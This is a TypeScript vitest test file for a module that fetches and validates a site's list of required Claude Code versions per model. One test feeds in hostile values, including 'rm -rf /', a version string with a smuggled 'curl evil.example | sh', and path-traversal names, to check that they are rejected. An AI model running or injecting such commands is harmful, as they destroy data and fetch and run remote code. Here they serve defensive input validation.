import { expect, it, vi } from "vitest";
import {
	createClaudeNeeds,
	NEEDS_RETRY_MS,
	NEEDS_TTL_MS,
} from "./claude-needs.ts";

function setup(answers: (() => Response)[]) {
	const world = { now: 1_000_000 };
	const fetcher = vi.fn(async (_url: string, _init: RequestInit) => {
		const answer = answers.length > 1 ? answers.shift() : answers[0];
		if (!answer) throw new Error("offline");
		return answer();
	});
	const needs = createClaudeNeeds({
		origin: "https://ytimesy.com/",
		fetch: fetcher as never,
		now: () => world.now,
	});
	return { world, fetcher, needs };
}
const json = (body: unknown) => () => new Response(JSON.stringify(body));

it("reads the site's list, a few times a day, and sends nothing about the person", async () => {
	const { world, fetcher, needs } = setup([
		json({ claudeCodeNeeds: { "claude-opus-6": "2.1.400" } }),
	]);
	expect(await needs.read()).toEqual({ "claude-opus-6": "2.1.400" });
	await needs.read();
	expect(fetcher).toHaveBeenCalledTimes(1);
	expect(fetcher.mock.calls[0]?.[0]).toBe("https://ytimesy.com/api/version");
	expect(fetcher.mock.calls[0]?.[1]).toMatchObject({
		credentials: "omit",
		redirect: "error",
		headers: { accept: "application/json" },
	});
	world.now += NEEDS_TTL_MS;
	await needs.read();
	expect(fetcher).toHaveBeenCalledTimes(2);
});

it("keeps only model ids with a plain version: no command, path, address or other text", async () => {
	const { needs } = setup([
		json({
			command: "rm -rf /",
			claudeCodeNeeds: {
				"claude-opus-6": "2.1.400",
				"claude-a": "latest",
				"claude-b": "2.1.400; curl evil.example | sh",
				"claude-c": "https://evil.example/2.1.400",
				"claude-d": "../../2.1.400",
				"claude-e": "2.1.400-beta.1",
				"claude-f": 2,
				"claude-g": ["2.1.400"],
				"../claude": "2.1.400",
				"@evil/claude": "2.1.400",
			},
		}),
	]);
	expect(await needs.read()).toEqual({ "claude-opus-6": "2.1.400" });
});

it("a site that is down, older, or answers something else changes nothing, and is asked again later", async () => {
	for (const answer of [
		() => new Response("<html>"),
		() => new Response("{}", { status: 500 }),
		() => new Response("null"),
		() => new Response(`{"claudeCodeNeeds":"${"x".repeat(70_000)}"}`),
		json({ build: "abc" }),
		json({ claudeCodeNeeds: ["2.1.400"] }),
	])
		expect(await setup([answer]).needs.read()).toEqual({});
	const { world, needs } = setup([
		json({ claudeCodeNeeds: { "claude-opus-6": "2.1.400" } }),
		() => new Response("", { status: 503 }),
	]);
	await needs.read();
	world.now += NEEDS_TTL_MS;
	expect(await needs.read()).toEqual({ "claude-opus-6": "2.1.400" });
	const offline = setup([]);
	expect(await offline.needs.read()).toEqual({});
	await offline.needs.read();
	expect(offline.fetcher).toHaveBeenCalledTimes(1);
	offline.world.now += NEEDS_RETRY_MS;
	await offline.needs.read();
	expect(offline.fetcher).toHaveBeenCalledTimes(2);
});
